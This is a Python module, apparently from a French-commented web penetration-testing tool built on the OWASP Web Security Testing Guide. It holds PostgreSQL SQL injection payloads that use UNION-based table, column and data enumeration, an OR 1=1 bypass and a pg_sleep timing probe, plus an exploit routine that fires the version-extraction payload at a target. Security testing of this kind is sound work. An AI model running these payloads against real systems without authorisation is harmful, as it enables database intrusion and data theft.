# modules/inpv/inpv_05_pgsql.py
"""
WSTG-INPV-05.4: Testing for SQL Injection (PostgreSQL)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

from typing import List, Dict, Optional
from modules.ipnv.inpv_05 import WSTG_INPV_05
from modules.base import Vulnerability, Severity

class WSTG_INPV_05_PGSQL(WSTG_INPV_05):
    """
    Module de test pour les injections SQL PostgreSQL
    """
    
    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "SQL Injection (PostgreSQL)"
        self.wstg_id = "WSTG-INPV-05.4"
        self.db_type = 'postgresql'
        
        # Payloads spécifiques PostgreSQL
        self.pgsql_payloads = {
            'version': "' UNION SELECT version()--",
            'tables': "' UNION SELECT tablename FROM pg_tables WHERE schemaname='public'--",
            'columns': "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='{}'--",
            'data': "' UNION SELECT {} FROM {}--",
            'error': "') OR 1=1--",
            'time': "'); SELECT pg_sleep(5)--"
        }
        
    async def exploit(self) -> List[Vulnerability]:
        """
        Exploitation spécifique PostgreSQL
        """
        self.logger.info(f"[EXPLOIT] SQL Injection PostgreSQL sur {self.target}")
        
        confirmed = []
        
        for vuln in self.vulnerabilities:
            # Extraire la version
            version = await self._extract_pgsql_version(vuln)
            if version:
                vuln.extracted_version = version
                vuln.confirmed = True
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)
        
        return confirmed
    
    async def _extract_pgsql_version(self, vuln: Vulnerability) -> Optional[str]:
        """
        Extrait la version PostgreSQL
        """
        url = vuln.url
        param = vuln.parameter
        
        payload = self.pgsql_payloads['version']
        test_url = self._build_url(url, param, payload)
        
        try:
            response, status, headers = await self.http.get(test_url)
            
            # Chercher la version dans la réponse
            import re
            version_match = re.search(r'PostgreSQL (\d+\.\d+)', response)
            if version_match:
                return version_match.group(1)
                
        except Exception as e:
            self.logger.debug(f"Erreur extraction version: {e}")
        
        return None